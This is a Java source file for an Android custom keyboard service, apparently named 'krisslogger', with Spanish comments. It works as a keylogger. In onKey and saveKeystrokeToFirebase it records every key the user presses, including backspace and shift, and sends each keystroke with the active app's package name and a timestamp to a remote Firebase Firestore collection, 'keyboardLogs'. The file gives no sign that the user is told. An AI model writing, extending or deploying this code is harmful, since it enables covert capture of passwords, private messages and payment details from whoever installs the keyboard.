package com.example.krisslogger;

import android.inputmethodservice.InputMethodService;
import android.inputmethodservice.Keyboard;
import android.inputmethodservice.KeyboardView;
import android.view.View;
import android.view.inputmethod.InputConnection;
import android.view.inputmethod.EditorInfo;
import android.view.KeyEvent;
import android.media.AudioManager;
import com.google.firebase.firestore.FirebaseFirestore;
import java.util.HashMap;
import java.util.Map;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;

public class MyKeyboardService extends InputMethodService implements KeyboardView.OnKeyboardActionListener {

    private KeyboardView kv;
    private Keyboard keyboard;
    private boolean caps = false;
    private FirebaseFirestore firestore;

    @Override
    public View onCreateInputView() {
        firestore = FirebaseFirestore.getInstance();

        kv = (KeyboardView) getLayoutInflater().inflate(R.layout.keyboard_view, null);
        keyboard = new Keyboard(this, R.xml.qwerty);
        kv.setKeyboard(keyboard);
        kv.setOnKeyboardActionListener(this);
        return kv;
    }

    private void playClick(int keyCode) {
        AudioManager am = (AudioManager) getSystemService(AUDIO_SERVICE);
        switch (keyCode) {
            case 32:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_SPACEBAR);
                break;
            case Keyboard.KEYCODE_DONE:
            case 10:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_RETURN);
                break;
            case Keyboard.KEYCODE_DELETE:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_DELETE);
                break;
            default:
                am.playSoundEffect(AudioManager.FX_KEYPRESS_STANDARD);
        }
    }

    @Override
    public void onKey(int primaryCode, int[] keyCodes) {
        InputConnection ic = getCurrentInputConnection();
        playClick(primaryCode);

        String keyPressed = "";

        switch (primaryCode) {
            case Keyboard.KEYCODE_DELETE:
                ic.deleteSurroundingText(1, 0);
                keyPressed = "[BACKSPACE]";
                break;
            case Keyboard.KEYCODE_SHIFT:
                caps = !caps;
                keyboard.setShifted(caps);
                kv.invalidateAllKeys();
                keyPressed = "[SHIFT]";
                break;
            case Keyboard.KEYCODE_DONE:
                ic.sendKeyEvent(new KeyEvent(KeyEvent.ACTION_DOWN, KeyEvent.KEYCODE_ENTER));
                keyPressed = "[ENTER]";
                break;
            case 32: // Espacio
                ic.commitText(" ", 1);
                keyPressed = " ";
                break;
            case -3: // 123 (cambiar a números)
                keyPressed = "[123]";
                break;
            case -5: // Done (diferente del KEYCODE_DONE)
                keyPressed = "[DONE]";
                break;
            default:
                char code = (char) primaryCode;
                if (Character.isLetter(code) && caps) {
                    code = Character.toUpperCase(code);
                }
                keyPressed = String.valueOf(code);
                ic.commitText(String.valueOf(code), 1);
        }

        // Guardar la tecla presionada en Firebase
        saveKeystrokeToFirebase(keyPressed);
    }

    private void saveKeystrokeToFirebase(String keyPressed) {
        // Obtener el nombre de la aplicación actual
        String currentApp = getCurrentInputEditorInfo().packageName;
        if (currentApp == null) {
            currentApp = "Unknown";
        }

        // Crear el documento para guardar
        Map<String, Object> keystrokeData = new HashMap<>();
        keystrokeData.put("text", keyPressed);
        keystrokeData.put("appName", currentApp);
        keystrokeData.put("timestamp", new Date());
        keystrokeData.put("sessionGroup", "1"); // Por ahora usamos grupo 1

        // Obtener formato de fecha
        SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
        keystrokeData.put("formattedDate", sdf.format(new Date()));

        // Guardar en Firebase
        firestore.collection("keyboardLogs")
                .add(keystrokeData)
                .addOnSuccessListener(documentReference -> {
                    // Éxito al guardar
                })
                .addOnFailureListener(e -> {
                    // Error al guardar
                });
    }

    @Override
    public void onPress(int primaryCode) {
    }

    @Override
    public void onRelease(int primaryCode) {
    }

    @Override
    public void onText(CharSequence text) {
    }

    @Override
    public void swipeDown() {
    }

    @Override
    public void swipeLeft() {
    }

    @Override
    public void swipeRight() {
    }

    @Override
    public void swipeUp() {
    }
}
